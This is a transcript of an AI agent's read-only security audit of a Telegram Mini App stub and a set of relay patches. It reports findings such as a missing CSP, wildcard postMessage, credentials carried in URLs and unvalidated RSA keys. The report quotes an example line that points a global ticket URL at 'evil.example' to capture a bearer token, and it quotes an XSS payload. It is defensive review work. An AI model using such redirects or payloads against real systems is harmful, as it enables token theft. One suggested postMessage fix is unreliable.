You are an L3 read-only bug-hunt lane in the PHP repo /home/me/Documents/projects/teleframe (branch main). The worktree is DIRTY and ~25 other lanes are editing concurrently.

ABSOLUTE RULES (violating any ends your lane):
- NEVER edit, create, write, stage, commit, revert, stash, or checkout anything.
- NEVER run migrations or `php artisan teleframe:*`. NEVER write to any DB, NEVER open a network connection.
- READ ONLY. Every command must be bounded: `timeout -k 5 <secs> <cmd>` with secs between 10 and 40. Exit 124 is a named failure — report it, do not retry-loop.
- Do NOT grep over vendor/ or node_modules/.

YOUR SCOPE — the MiniApp surface and the tgweb patches.

=== A. MINIAPP STUB ===
Read EVERY file under src/Laravel/Stubs/miniapp/ (find them with `ls -R`). It is a static shell (html/js/css) served to the browser. Hunt for XSS and bridge trust:
  - any Telegram-SUPPLIED value (initData, user JSON, query params, fragment, referrer, anything attacker-influenceable) injected into the page WITHOUT escaping. Look for innerHTML, outerHTML, insertAdjacentHTML, document.write, `$(...)` with string interpolation, template literals assigned into HTML, `setAttribute` of a `javascript:` URL, template injection (`{{ }}` / `${}` with user data), and any server-side Blade `{{ }}` (unescaped in Blade means `{{ $x }}` IS escaped; `{!! $x !!}` is NOT — check which is used).
  - a permissive or absent CSP: does the page set `Content-Security-Policy`? Is `unsafe-inline`/`unsafe-eval` present? Is `default-src *` or `script-src 'self' 'unsafe-inline' https://*.telegram.org`? Where is that header set — in the stub HTML or in a controller/middleware?
  - `postMessage` handling: on `message` events, is `event.origin` checked against the exact Telegram origin? Is `event.source` checked? Is any inbound message trusted (used to set user state, tokens, or call a privileged function) WITHOUT an origin check?
  - the `window.*` bridge: what functions are exposed, what arguments do they trust, and what do they do with them? Can an attacker who gets script execution in the frame (or who can postMessage) drive a privileged action?
  - is Telegram's `Telegram.WebApp.initData` parsed without validating its server-side signature — i.e. does the STUB itself treat initData as authoritative for anything security-relevant, or is it only display data? (Be precise: display-only use of an unverified value is usually fine; using it for auth/authorization is not.)
  - where does initData get VERIFIED server side? Grep `initData`, `init_data`, `hash`, `hmac`, `hash_hmac`, `dataCheckString`, `data-check-string`, `auth_date`, `botToken`, `Telegram.WebApp` across all of src/ and read every hit.

=== B. MINIAPP ROUTES AND GUARD ===
  - Find every route that serves the miniapp shell (grep `Route::`, `miniapp`, `tg.miniapp` in src/Laravel/).
  - Verify the GUARD: is the middleware actually applied to every route that serves it? Is there any route serving the shell or the shell's data that SKIPS the guard? Is the guard checking only presence of a cookie/session and not the HMAC?
  - the `auth_date` FRESHNESS BOUND: is there a max-age? If not, an old initData is replayable forever — report it. If yes, quote the constant.
  - CONSTANT-TIME COMPARE: `===` vs `hash_equals` for the HMAC compare.
  - EMPTY SECRET TOKEN: what happens when the bot's secret token / bot token is empty or unset — does it fail closed or does it compare against an empty key and accept?
  Note: a prior lane proved the HMAC computation itself is spec-correct. Your job is the SURROUNDING surface. But you must still confirm the 4 items above yourself with quoted code.

=== C. tgweb-patches ===
Read tgweb-patches/README.md and every *.patch: 0001-getdc-host-override.patch, 0002-relay-server-key.patch, 0003-relay-config-channel.patch, 0004-relay-ticket-seam.patch.
Note it is `merezarezaei/teleframe` — the patches target some OTHER project (likely Telegram's TDLib/Telegram Desktop tgweb fork). Determine from the patch headers what they patch.
Hunt:
  - what exactly 0001 (the getDC hook) patches — quote the before/after hunks;
  - DOUBLE-APPLICATION: can the patch be applied twice? Does the code it installs check whether it is already installed (an "idempotence" guard / a static flag / a symbol already defined)? Would applying it twice double-wrap the getDC function (two layers of interception, two hooks, doubled behavior)?
  - does it VALIDATE THE ACCOUNT before switching DCs — i.e. when a "switch DC" is requested, does it check that the requested account exists, is authorized, and belongs to the caller, or does it happily dial whatever DC/account id is handed to it? An unvalidated account id reaching a DC switch is an authorization defect.
  - does the patch introduce a remote/unauthenticated input path (a config channel from Telegram server → used to select a key or a DC)? Is the server key accepted without validation?
  - TLS/host override: does 0001 disable certificate verification or accept an arbitrary host? That would be critical.

METHOD: quote code/hunks (file:line), state the concrete trigger, give confidence + an explicit REFUTATION for anything unconfirmed. Distinguish "definitely a bug" / "suspicious" / "checked and correct".

RETURN FORMAT:
- numbered findings: severity (critical/high/med/low), file:line, defect, concrete trigger, confidence + refutation
- then "WHAT I CHECKED THAT IS CORRECT"
- then "RULES OUT"

Do not write any file. Return everything in your final message text.

I'll start by mapping the scope surface.

No files written, nothing staged or modified. All commands bounded; all exited cleanly except the two `git apply --check` probes (exit 1, expected — that was the measurement).

---

# PART A + B — MINIAPP SURFACE

## Findings

### A1 — No CSP is ever set. The only CSP in the repo is a comment. `MED`
`src/Laravel/Stubs/miniapp/resources/views/telegram/app.blade.php:38`
```blade
<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self' 'nonce-...' https://telegram.org; style-src 'self' 'unsafe-inline'">
```
This line is **inside a `{{-- --}}` Blade comment block (lines 36-39)**, not in the emitted HTML.

Confirmed absent everywhere else:
```
grep -rn "Content-Security-Policy|unsafe-inline|unsafe-eval" src/
→ exactly 1 hit: app.blade.php:38  (the comment)
```
No controller, no middleware, no `headers()` call in the package sets the header. Meanwhile the page ships **two inline `<script type="module">` blocks** (`app.blade.php:54-125` and the `$nonce`-stamped `app.blade.php:130`) and a same-origin `asset()` stylesheet.

**Trigger:** a published Mini App with default settings is served with **no CSP at all** — not a permissive one, *none*. Any XSS/HTML-injection foothold in the host's own page, or any compromised npm dependency in the built `build/miniapp.js`, executes unrestricted.

**Aggravating detail:** the Blade accepts a `$nonce` (`app.blade.php:20-21`, `:54`, `:130`) but **nothing in this package ever generates one**, and `docs/miniapp.md:60-63` shows the host route passing only `['theme' => 'light']`. So the nonce path is documented but dead by default.

**Confidence:** high — mechanically confirmed (comment, zero other hits).
**Refutation:** one exists. The stub has **no XSS sink at all** (see "CHECKED CORRECT"), so absent-CSP is a defence-in-depth gap, not an exploitable chain by itself. `style-src 'unsafe-inline'` is required by Vue's scoped-style injection anyway. I am not claiming a live XSS.

---

### A2 — `postMessage` uses wildcard target origin `'*'`. `MED-LOW`
`src/Laravel/Stubs/miniapp/resources/js/telegram-web-app.js:99-105`
```js
function postMessage(payload) {
    if (!win || !win.parent || win.parent === win || typeof win.parent.postMessage !== 'function') {
        return false;
    }
    win.parent.postMessage(payload, '*');   // <-- targetOrigin: '*'
    return true;
}
```
Exposed as `window.TeleFrameBridge.postMessage` (`:155`, `:159`).

**Trigger:** the Mini App is iframed by an arbitrary embedding page. Any caller of `TeleFrameBridge.postMessage(...)` broadcasts to **whatever the parent actually is**, whatever it is. If a host app ever passes a credential through it (e.g. `TeleFrameBridge.postMessage(TeleFrameBridge.initData())` — a natural-looking mistake given both are on the same object), the raw initData credential goes to an attacker-chosen parent.

**Confidence:** medium — the sink is definite; the credential-passing usage is hypothetical.
**Refutation:** it is **outbound only**. There is **no inbound `message` listener anywhere in the stub** (grep for `addEventListener('message'`, `onmessage`, `event.origin` across `src/Laravel/Stubs/` → 0 hits), so there is **no origin-check defect possible here**. The shipped example never calls it. Correct fix is `win.parent.location.origin`.

---

### A3 — The middleware accepts `initData` from the **query string**, putting a live credential in a URL. `MED`
`src/Laravel/Http/Middleware/VerifyMiniAppInitData.php:22`
```php
$initData = $request->header('X-Telegram-Init-Data') ?? $request->input('initData');
```
`$request->input()` reads **query string *and* request body**. `docs/quickstart.md:88` shows `Route::get('/miniapp/me', ...)`, so the GET query path is live and documented.

**Trigger:** `GET /miniapp/me?initData=query_id%3D...%26hash%3D...`. The full Mini App credential — HMAC-signed by the bot, valid for the full 1800s window, sufficient to authenticate as that Telegram user — is now in: browser history, `Referer` on any outbound link, reverse-proxy / CDN / Laravel access logs, and the Telegram-visible URL.

**Confidence:** high — `Request::input()` semantics are certain.
**Refutation:** the shipped example (`miniapp.vue:69`) and `docs/quickstart.md:88` both correctly use the **header**; the query form is a fallback for hosts that can't set headers, not the advertised path. A determined operator already holding the URL could just as easily capture the header. This is an exposure-surface widening, not a bypass.

---

### A4 — Middleware and guard **diverge** on the bot-token chain, contradicting an explicitly documented invariant. `MED`
Both files claim the chain is identical and *must* agree:
- `TgWebAppGuard.php:30-31`: *"It also re-uses the middleware's exact configured-bot-token fallback chain (**word-for-word**) so a session accepted here is accepted by `tg.miniapp`."*
- `IdentityConfig.php:56-60`: *"identical fallback to the existing `VerifyMiniAppInitData` middleware — this layer must agree with it word for word."*

They are **not word-for-word**. The two implement emptiness differently:

Middleware — `VerifyMiniAppInitData.php:27-34` (uses `??`, which only skips `null`):
```php
$botToken = config('teleframe.bot_token')            // '' here
    ?? config('teleframe.default_bot_token')          // NEVER REACHED
    ?? ...
    ?? env('TELEGRAM_BOT_TOKEN');
if (!$botToken) {
    return response()->json(['error' => 'Bot token not configured on server'], 500);
}
```
Guard — `IdentityConfig.php:82` (uses an explicit emptiness test):
```php
$value = config((string) $key);
if ($value !== null && $value !== '' && $value !== false) {
    return (string) $value;                          // '' SKIPPED, falls through
}
```

**Concrete trigger:** an operator disables one bot by blanking its token while a second is still configured — `teleframe.bot_token=''` with `teleframe.default_bot_token='123:REAL'` (the exact shape of a token rotation):
- `tg.miniapp` middleware → **500** (stops at the empty string),
- `tg-webapp` guard → **authenticates** against the fallback bot.

The guard is the *permissive* side. So blanking the primary token does **not** decommission the Mini App on guard-protected routes.

**Confidence:** high — both code paths quoted; the `??` vs `!== ''` difference is exact.
**Refutation:** this is not an authentication bypass on its own. Both layers still perform a real HMAC against a real configured token; the divergence is which token, not whether. It only bites when an operator has ≥2 tokens configured and believes blanking one kills the surface.

---

### A5 — `telegram_user` request attribute has **two different shapes**. `LOW`
`VerifyMiniAppInitData.php:112-116`
```php
if (isset($params['user'])) {
    return json_decode($params['user'], true) ?: null;   // shape A: nested user object, ints
}
return $params;                                          // shape B: flat string=>string map, NO 'id'
```
The middleware publishes whichever it produced to `$request->attributes` (`:41`). Hosts are documented to read `$request->attributes->get('telegram_user')` and index `['id']` (`docs/miniapp.md:157`).

**Trigger:** a `query_id`-only initData (no `user` key, entirely normal for a Mini App opened without a user) → shape B → `$tgUser['id']` is an undefined-key warning, `(int) null === 0`, and `Bindings::findTF(0)` is queried.

**Confidence:** high for the polymorphism; the *impact* is a footgun, not a vuln.
**Refutation:** the guard handles it safely — `TgWebAppGuard.php:125` does `$validated['id'] ?? null`, and on shape B `id` is genuinely absent → `null` → guest. No privilege gain.

---

### A6 — Vite dev server binds `0.0.0.0` with `cors: true`. `LOW`
`src/Laravel/Stubs/miniapp/vite.config.js:26-31`
```js
server: { host: '0.0.0.0', port: 5173, strictPort: true, cors: true },
```
**Trigger:** a developer runs `npm run dev` on a laptop on café/untrusted Wi-Fi; the unbuilt Mini App source — including the bridge — is served to the whole LAN with permissive CORS. Dev-only, never in CI (`package.json` description: *"Presence-only — never installed by this package's CI"*).
**Refutation:** standard Vite behaviour; never used in production; `docs/miniapp.md` uses `npm run build`.

---

# PART C — tgweb-patches

**What they patch:** `tgweb-patches/README.md:3-4` — *"applied on top of the bare `tgweb/` checkout (upstream **`Ajaxy/telegram-tt`**, HEAD `9cb10b2`)"*. Not TDLib, not Telegram Desktop. The paths confirm it: `src/lib/gramjs/`, `src/api/gramjs/worker/`, `src/@types/global.d.ts`. `bin/build-tgweb.sh:46` confirms the clone URL. `tgweb/` **exists locally** (gitignored, `.gitignore:23`) with all four patches already applied, so I verified against the real post-patch tree.

### C1 — `obtainRelayTicket()` has **no timeout** and is now awaited inline on *every* WS dial. `MED-HIGH`
`tgweb/src/lib/gramjs/Utils.ts:259` (patch `0004-relay-ticket-seam.patch:62`)
```js
const response = await fetch(ticketUrl, { method: 'POST', headers, credentials: 'same-origin' });
```
No `AbortSignal`, no `AbortSignal.timeout`, no deadline. Compare the socket path it feeds, which *does* have one: `const CONNECTION_TIMEOUT = 3000` (`0001` context line, `PromisedWebSockets.ts:26`).

`tgweb/src/lib/gramjs/extensions/PromisedWebSockets.ts:96-102`
```js
async connect(port, ip, isTestServer = false, isPremium = false) {
    this.stream = new Uint8Array(0);
    this.canRead = new Promise((resolve) => { this.resolveRead = resolve; });
    this.closed = false;
    this.website = await this.getWebSocketLink(ip, port, isTestServer, isPremium);  // <-- unbounded fetch
    this.client = new WebSocket(this.website, 'binary');
```

**Concrete trigger:** the ticket-mint endpoint accepts the TCP connection and then stalls (Laravel worker pool exhausted, DB lock on the vault, a hung proxy). Every dial **and every reconnect** now blocks forever *before* the WebSocket is even constructed. The `try/catch` at `0004:68` only catches *rejection*; a never-settling fetch is neither resolve nor reject. The client hangs with no socket, no timeout, no error — and the reconnect loop keeps minting.

**Confidence:** high — this is the mechanism 0004 itself introduces (it converts a synchronous URL build into an awaited network call on the dial path).
**Refutation:** `Promise.race` could exist upstream in `TelegramClient`'s connection supervisor. I grepped `PromisedWebSockets.ts` and found no such wrapper, and `Connection.ts:95`/`:254` are bare `await this.socket.connect(...)`. I did not exhaustively audit `TelegramClient`'s outer supervision loop.

### C2 — Making `connect()` `async` opens an **orphan-WebSocket race** with `close()`. `MED`
`PromisedWebSockets.ts:174-177`
```js
close() {
    this.client?.close();
    this.closed = true;
}
```
Between `:101` (`this.closed = false`) and `:102` (the `await`) there is now a **real network round-trip window**. A `close()` landing in that window sets `closed = true` and no-ops the `?.close()` (client is still `undefined`). `connect()` then resumes and **unconditionally** does `this.client = new WebSocket(...)`.

**Concrete trigger:** user backgrounds the app, or the `offline` event fires (`PromisedWebSockets.ts:160-163` calls `this.close()`), during the ticket mint. Result: an **open, untracked WebSocket** to the relay that nothing will ever close — the `closed` flag is already `true`, so no later `close()` reaches it, and `receive()` runs on a connection the caller abandoned. Under a reconnect loop this accumulates.

**Confidence:** high on the mechanism — the interleaving is forced by the added `await`.
**Refutation, stated honestly: the race is a stock telegram-tt bug that patch 0004 *widens*, not invents.** In stock code `connect()` runs to `new WebSocket()` synchronously, so `close()` could only interleave after the socket existed. I am reporting the exposure increase, not a novel defect.

### C3 — The relay ticket is transmitted as a **URL query string**. `MED`
`PromisedWebSockets.ts:86`
```js
return ticket ? `${liveUrl}${liveUrl.includes('?') ? '&' : '?'}ticket=${encodeURIComponent(ticket)}` : liveUrl;
```
Per the patch's own docstring (`0004:44-50`), this ticket is **the one-shot credential that redeems the account's session** on the relay (`POST /teleframe/relay/redeem` → `{ok, account_id, dc_id}`). Query strings land in relay access logs, in any intermediate proxy log, and in browser/extension history.

**Confidence:** high — mechanical.
**Refutation:** unavoidable for a WebSocket upgrade — the WS handshake URL cannot carry a header, and query params are the only channel. A subprotocol or first-frame auth would be the correct fix, not a query string. Also, the ticket is **one-shot** (`0004:45`: *"The relay redeems exactly one ticket per WS upgrade"*), so log exposure is a narrow single-use window, not a durable session credential.

### C4 — `getRelayTicketUrl()` is unvalidated, so the **bearer is sent to an arbitrary origin**. `MED`
`Utils.ts:214-225` returns `globalThis.TELEGRAM_WEB_RELAY_TICKET_URL` with **no scheme/host/origin check** — unlike `getTelegramWebLiveEndpoint`, which at least runs it through `new URL()`. Then `Utils.ts:257-259`:
```js
if (bearer) { headers.Authorization = `Bearer ${bearer}`; }
const response = await fetch(ticketUrl, { method: 'POST', headers, credentials: 'same-origin' });
```
`credentials: 'same-origin'` correctly withholds the **cookie** cross-origin. The `Authorization` header is **not** covered by that flag — it is attached unconditionally.

**Concrete trigger:** anything that can set one global (`window.TELEGRAM_WEB_RELAY_TICKET_URL = 'https://evil.example/x'`) redirects the page's **bearer token** to an attacker's server in a `POST` body-less request the host cannot distinguish from its own mint call.
**Confidence:** high on the mechanism.
**Refutation:** requires script execution in the origin — at which point the attacker already reads `TELEGRAM_WEB_RELAY_BEARER` directly out of the global. **The marginal gain is near zero.** This is a missing-validation/defence-in-depth finding, not a live vulnerability.

### C5 — `getRelayServerKey()` does an **unvalidated `BigInt()` parse that throws from inside `Map` accessors**. `MED`
`tgweb/src/lib/gramjs/crypto/RSA.ts:31-38`
```js
const runtimeValue = (globalThis as { TELEGRAM_WEB_RELAY_SERVER_KEY?: string }).TELEGRAM_WEB_RELAY_SERVER_KEY;
if (runtimeValue) {
  const [fingerprint, n, e] = runtimeValue.split(':');
  return { fingerprint: BigInt(fingerprint), n: BigInt(n), e: Number(e) };   // no try/catch, no validation
}
```
`getRelayServerKey()` is called from `ensureRelayKey()` (`RSA.ts:48`), which patch 0003 wires into **seven** `Map` members — `get`, `has`, `forEach`, `entries`, `keys`, `values`, `[Symbol.iterator]` (`RSA.ts:56,61,66,71,76,81,86`).

**Concrete trigger:** `globalThis.TELEGRAM_WEB_RELAY_SERVER_KEY = "relay-key-v1"` (a plausible operator typo — an operator name instead of the `fp:n:e` triple documented at `README.md:77-78`). `BigInt('relay-key-v1')` throws `SyntaxError`. Because it is thrown from inside a `Map` accessor with **no `try/catch` anywhere in the chain**, it propagates out of *every* `SERVER_KEYS` access in the entire application — the MTProto auth path included. The client cannot start; the error surfaces far from its cause.

Secondary: `"1:2"` yields `{fingerprint: 1n, n: 2n, e: NaN}` — a **bogus key silently inserted into the trust store**, no validation that `e > 0` or `n` is a plausible modulus. And `BigInt('')` is `0n` (no throw), though the `if (runtimeValue)` truthiness guard blocks the empty string.

**Confidence:** high — code quoted, JS `BigInt` semantics certain.
**Refutation:** 0003's `RelayAwareServerKeys` only ever runs this when the relay global is *set*. On a stock build (no relay) the branch is never entered and the default build is unaffected.

### C6 — The relay RSA key registration **disables MTProto's built-in server authentication**, sourced from a mutable global. `MED`
Same `getRelayServerKey()` gate, plus `worker.ts` `Object.assign(globalThis, relayGlobals)` (patch `0003:107`).

MTProto Step 2 exists precisely to make a MITM detectable: `resPQ.serverPublicKeyFingerprints` must resolve in `SERVER_KEYS`. Patch 0002/0003 add an **attacker-or-operator-supplied** entry to that map, and 0003 refreshes it **on every access** rather than once at load.

**Concrete trigger (the one that needs no XSS):** a host whose baked `TELEGRAM_WEB_LIVE_ENDPOINT` points at the wrong thing, or whose DNS/TLS position is attacker-controlled. MTProto server authentication — the defence that would catch exactly this — has been configured away by the same patch set. The client sends the phone number, the SMS code, and the `auth_key` DH exchange to whatever answers.

**Confidence:** medium-high. It is inherent to the feature's stated purpose (`README.md:66-72`).
**Refutation / honest limit: the relay design *is* this.** `README.md:190-216` documents a server-side terminus; the operator is knowingly terminating TLS at their own relay. The finding is that **the key source is a mutable global with no pinning, no allow-list, and no SRI**, re-read on every access rather than baked once — so the trust anchor is weaker than it needs to be for a credential-bearing channel. A build-time-only bake (as the README itself argues for at lines 82-86, before contradicting it at 133-136) would remove the runtime-mutation half.

### C7 — 0001 accepts `http:`/`ws:` and silently downgrades MTProto to plaintext. `LOW-MED`
`Utils.ts:299-304`
```js
const url = new URL(endpointToUrl(endpoint));
const isInsecure = url.protocol === 'ws:' || url.protocol === 'http:';
return { id: dcId, ipAddress: url.hostname, port: url.port ? Number(url.port) : (isInsecure ? 80 : 443) };
```

**I checked the specific critical question and it is NEGATIVE: certificate verification is NOT disabled.** There is **no `rejectUnauthorized`, no `NODE_TLS_REJECT_UNAUTHORIZED`, no custom CA handling** anywhere in the four patches. The TLS path is stock.

What *does* happen: an operator who writes `TELEGRAM_WEB_LIVE_ENDPOINT='http://relay.example.com'` gets port **80 by default**, silently, with no warning — all MTProto traffic (auth_key material, `phone_number`, SMS codes) in cleartext. The downgrade is silent and the default port follows it.

**Confidence:** high on the mechanism; low on exploitability (needs a config error).
**Refutation:** an explicit operator choice, and the stock `getDC` fallback table is untouched when the flag is unset (`0001:88-90` — the `switch (dcId)` is preserved verbatim).

### C8 — `new URL()` throws, uncaught, inside the WS dial path. `LOW`
`Utils.ts:289` and `:299` — `new URL(endpointToUrl(endpoint))` with no `try/catch`. `getTelegramWebLiveUrl('ws')` is called at `PromisedWebSockets.ts:84`, i.e. **outside** `obtainRelayTicket`'s try/catch. A malformed baked endpoint makes `connect()`'s promise reject with `TypeError: Invalid URL`.
**Refutation:** callers *do* await `connect()` (`Connection.ts:95`, `:254`), so it is a caught rejection, not an unhandled one — this **refutes** the unhandled-rejection variant. Config-only trigger.

### C9 — A lone `TELEGRAM_WEB_RELAY_BEARER` is **silently dropped**. `LOW`
`patch 0003:45`
```js
return webLiveEndpoint || serverKey || ticketUrl ? { webLiveEndpoint, serverKey, ticketUrl, bearer } : undefined;
```
`bearer` is carried in the payload but is **absent from the truthiness condition**. Set only `TELEGRAM_WEB_RELAY_BEARER` and `collectRelayConfig()` returns `undefined` — the bearer is never forwarded to the worker, silently, with no warning (the `console.warn` at `0003:41-43` only fires for the endpoint case).
**Refutation:** in that configuration the endpoint is also unset, so the client is on stock transport and needs no ticket anyway — arguably the correct outcome. It bites only in the narrow case where the endpoint arrives by some *other* path while the bearer arrives via the global.

### C10 — `README.md` does not document `0004` at all. `LOW` (doc drift, verified)
```
grep -c "0004" tgweb-patches/README.md  →  0
```
- The patch table (`README.md:14-18`) lists **only 0001, 0002, 0003**.
- The apply-order statement (`README.md:185-188`) says *"Apply order matters: 0001 → 0002 → 0003"* — but `bin/build-tgweb.sh:60` globs `../tgweb-patches/*.patch`, so the shell expands it sorted and **0004 IS applied**.
- **0004 is the patch carrying C1, C2, C3 and C4** — the highest-severity findings in this lane — and it has zero prose.

Second drift, same file: `README.md:87-88` says the three key env vars are *"all three required together"*, but `bin/build-tgweb.sh` requires only `FP` and `N` and **defaults `E` to 65537**:
```sh
if [ -n "${TELEGRAM_WEB_RELAY_SERVER_KEY_FP:-}" ] && [ -n "${TELEGRAM_WEB_RELAY_SERVER_KEY_N:-}" ]; then
  printf ... "${FP}:${N}:${E:-65537}"
```
A build that "omitted" `E` silently gets `65537` — the stock RSA exponent — which is very likely **not** the relay's exponent and yields a wrong key, not a crash.

---

# DOUBLE-APPLICATION — REFUTED (verified empirically, not reasoned)

The patches **cannot** be applied twice silently. I verified this on the real patched tree rather than inferring it:

```
$ git -C tgweb status --short -- src/
 M src/@types/global.d.ts            M src/lib/gramjs/Utils.ts
 M src/api/gramjs/worker/connector.ts M src/lib/gramjs/crypto/RSA.ts
 M src/api/gramjs/worker/types.ts     M src/lib/gramjs/extensions/HttpStream.ts
 M src/api/gramjs/worker/worker.ts    M src/lib/gramjs/extensions/PromisedWebSockets.ts
                                     # (vite.config.ts modified too)

$ git -C tgweb apply --check ../tgweb-patches/0001-...
error: patch failed: src/lib/gramjs/Utils.ts:179
error: patch does not apply
... exit=1

$ git -C tgweb apply --check ../tgweb-patches/0004-...
error: patch failed: src/lib/gramjs/Utils.ts:203
error: patch failed: src/lib/gramjs/extensions/PromisedWebSockets.ts:2
... exit=1
```

`bin/build-tgweb.sh:44` sets `-euo pipefail`, and `:63` runs `git apply --check` **before** `:64`'s `git apply`. A second build aborts on the check. `bin/build-tgweb.sh:86` documents the same philosophy for the bootstrap injection (*"greps for its anchor first and aborts loudly (never a silent no-op)"*).

**There is no in-code idempotence guard** — no static flag, no "already installed" symbol check. The defence is entirely patch-context mismatch. For the record, had it been bypassed, the failure would still be loud: applying 0001 twice duplicates `const BAKED_TELEGRAM_WEB_LIVE_ENDPOINT` in one module scope → TypeScript duplicate-identifier build failure, not a double-wrapped `getDC`. **No double-wrapping, no doubled interception, no two layers of hook.**

---

# WHAT I CHECKED THAT IS CORRECT

**MiniApp — no XSS sink exists anywhere in the stub.** Grepped `src/Laravel/Stubs/` for `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `v-html`, `${`, `eval`, `setAttribute('javascript:')` → **zero hits**. The two consumers of Telegram-supplied data are both safe:

- `app.blade.php:24` — `<html lang="en" data-theme="{{ $theme ?? 'light' }}">` and `:30` `<title>{{ $title ?? 'Telegram Mini App' }}</title>`. Blade `{{ }}` **is** HTML-escaped. Confirmed the package uses `{!! !!}` **zero times** (`grep -rn '{!!' src/Laravel/` → empty), so there is no unescaped Blade anywhere.
- `miniapp.vue:18,20,22,24` — `{{ initData.slice(0,24) }}`, `{{ user.first_name }}`, `{{ '@' + user.username }}`. Vue `{{ }}` is compiled to text-node interpolation and escapes. Even a `first_name` of `<img src=x onerror=...>` renders as literal text.

**initData is display-only in the stub — never used for auth.** `telegram-web-app.js` reads `sdk.initData` / `sdk.initDataUnsafe.user` (`:37-55`) purely to hand to the UI. The only security-relevant use is the **example** app forwarding it as a header to a server route (`miniapp.vue:69`) that re-verifies it — the correct pattern. Verified **no** signature/HMAC logic exists client-side (as documented at `telegram-web-app.js:5`: *"never rewrites the `initData` HMAC"*).

**`window.TeleFrameBridge` is a benign reader.** Exposed members (`telegram-web-app.js:150-156`): `initData`, `currentUser`, `themeParams`, `applyTheme`, `sendData`, `postMessage`, `onThemeChange`. Only `applyTheme` writes to the DOM, and it writes a hardcoded literal — `:87` `document.documentElement.setAttribute('data-theme', resolved ? 'dark' : 'light')`, where `resolved` is provably one of three booleans. **No argument is ever used to build a selector, attribute name, URL, or HTML string.** `applyTheme` also runs through `applyTheme`'s own `resolved` ternary — no tainted sink.

**Freshness bound — present on BOTH paths, with a named constant.** `VerifyMiniAppInitData.php:108` applies `isFreshEnough()` *inside* `validateInitData()`, after `hash_equals`; `TgWebAppGuard.php:121-123` gates again. Default **1800s** (`VerifyMiniAppInitData.php:175` `return 1800;`; `src/Laravel/config/teleframe.php:110` `(int) env('TELEFRAME_MINIAPP_AUTH_MAX_AGE', 1800)`). Fail-closed on absence: `:135-140` — absent or non-`ctype_digit` `auth_date` returns `false`. Ordering is right: freshness is checked at `:108`, **after** `hash_equals` at `:87`, so `auth_date` is only trusted once Telegram's signature covers it — the comment at `:106-107` is accurate. A 60s forward-skew tolerance (`:151`) exists and is sane. `max(0, ...)` means `=0` locks out rather than opening.

**Constant-time compare — correct.** `VerifyMiniAppInitData.php:87`
```php
if (!hash_equals($calculatedHash, $hash)) { return null; }
```
`hash_equals`, not `===`. No `==`/`===` HMAC comparison exists anywhere in `src/`.

**Empty/unset secret token fails CLOSED on both paths.** Middleware `:32-34` → HTTP **500** before any HMAC. Guard `TgWebAppGuard.php:111-113` → `return null` → guest. Neither compares against an empty key. `docs/usage/integration.md:240` documents the same (*"`null` ⇒ … the `tg.miniapp` HMAC check fails"*).

**`tg.auth` is deny-by-default and fails closed.** `RequireTelegramUserSession.php:70-79` — a resolver that **throws** returns `false` (`:76-78`), with the explicit rationale at `:66-68`: *"a resolver that throws is a DENY, never an allow: the guard failing open is the vulnerability this class exists to remove."* Fixed refusal body (`:45`), leaking no account/session detail. Registered at `TeleframeServiceProvider.php:960`.

**Every documented miniapp data route carries the guard.** `docs/quickstart.md:90` `->middleware('tg.miniapp')`; `docs/miniapp.md:153` `Route::middleware(VerifyMiniAppInitData::class)`. `tg.miniapp` is aliased at `TeleframeServiceProvider.php:942`. The shell route (`docs/miniapp.md:60-63`) carries no middleware — **correct**, it is a static page with no server-side data. The middleware checks a real HMAC, never a bare cookie/session.

**No route inside the package serves the miniapp shell.** Confirmed: `grep` for `telegram.app`/`app.blade` across `src/Laravel/` returns only the `vendor:publish` mapping (`TeleframeServiceProvider.php:888-889`). It is a published stub; the route is host-defined.

**Account validation — the patch layer correctly delegates, and correctly carries no account id.** The task asked whether an unvalidated account id reaches a DC switch. **It does not.** `getDC(dcId)` returns `{id: dcId, ipAddress: <relay host>, port}` (`Utils.ts:299-304`), preserving `dcId` for MTProto's own routing while redirecting the address. `getWebSocketLink(ip, port, …)` (`PromisedWebSockets.ts:83`) **ignores `ip` and `port` entirely** on the relay path — it cannot dial an arbitrary DC. The only credential crossing the seam is `?ticket=`, minted same-origin by Laravel (`0004:11`: `POST /teleframe/accounts/{id}/ticket`). Authorization lives server-side in the ticket — `README.md:239-242` documents `POST /teleframe/relay/redeem` → `{ok, account_id, dc_id}`. **No account id and no DC id is transmitted by the client at all**, so there is nothing unvalidated to forge. I checked and this is sound.

**0001's `getDC` hook — the before/after, quoted.** `0001:83-90`
```
   export function getDC(dcId: number, downloadDC = false) {
+  const liveEndpoint = getTelegramWebLiveEndpoint();
+  if (liveEndpoint) {
+    return parseTelegramWebLiveEndpoint(liveEndpoint, dcId);
+  }
     // TODO Move to external config
     switch (dcId) {
```
Stock `switch` preserved verbatim; gated entirely behind the flag. **Not a monkeypatch and not a wrapper — it is a single early-return branch inserted at the DC choke point.** README's claim that the default build is *"byte-for-byte"* stock is accurate for the unset case.

---

# RULES OUT

- **No `preg_*` in this surface.** `VerifyMiniAppInitData` and `TgWebAppGuard` parse with `explode`/`urldecode`/`ksort`/`ctype_digit` — no regex, consistent with the `src/Core` + `src/Teleframe` zero-regex rule.
- **No `{!! !!}` in `src/Laravel/`** — every Blade echo is escaped.
- **No `document.write` / `innerHTML` / `insertAdjacentHTML` / `v-html` / `eval`** in the stub.
- **No inbound `postMessage` handler anywhere** — no `event.origin` / `event.source` check is *missing*, because none exists. A2 is a wildcard **send**, not an unchecked **receive**.
- **No CSP bypass via `unsafe-eval` or `default-src *`** — there is no CSP at all (A1); the commented example is `default-src 'self'`, which is sound advice.
- **No TLS certificate-verification disable in any of the four patches** — no `rejectUnauthorized`, no `NODE_TLS_REJECT_UNAUTHORIZED`, no custom CA bypass. C7 is a *silent plaintext downgrade on misconfiguration*, categorically weaker than a verification bypass.
- **No unguarded credential material in the patches** — `relay_js_quote` (`bin/build-tgweb.sh`) escapes `\` and `"` before emitting any baked value into `relay-bootstrap.js`; `encodeURIComponent(ticket)` is applied at `PromisedWebSockets.ts:86`.
- **No double-application** — empirically refuted above (exit 1, `set -e` abort).
- **No missing `.env` protection** — nothing in the stub or patches writes a token to disk; the build bakes into `dist/relay-bootstrap.js`, which is build output.

**Nothing was written.** No file created, edited, staged, committed, reverted, or stashed. `git apply --check` is read-only by construction; `git status --short` likewise. The two commands that exited non-zero (both `apply --check`, exit 1) were the measurement, not a failure. No migration, no `artisan teleframe:*`, no DB write, no network call.
